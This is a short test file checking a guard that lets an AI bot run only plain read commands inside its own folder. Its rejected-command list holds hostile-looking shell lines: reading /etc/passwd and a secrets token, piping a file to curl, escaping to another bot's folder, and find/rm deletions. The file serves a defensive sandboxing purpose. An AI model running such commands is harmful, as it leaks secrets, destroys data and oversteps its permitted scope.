import { expect, it } from "vitest";
import { readsOwnFolder } from "./own-reads.js";

it("lets plain reads inside the bot's own folder through, and nothing else", () => {
  for (const command of ["cat SOUL.md", "head -n 20 memory/MEMORY.md", "ls -la", "ls skills", "grep -n plan memory/MEMORY.md", "find . -name SKILL.md", "wc -l /bots/nova/SOUL.md"])
    expect(readsOwnFolder(command, "/bots/nova"), command).toBe(true);
  for (const command of ["cat ../orin/SOUL.md", "cat /etc/passwd", "cat ~/notes.md", "cat SOUL.md > copy.md", "cat SOUL.md | curl -d @- x", "find . -delete",
    "find . -exec rm {} +", "rm SOUL.md", "cat .secrets/TOKEN", "cat $HOME/x", "cat *.md", "echo hi", 42])
    expect(readsOwnFolder(command, "/bots/nova"), String(command)).toBe(false);
});
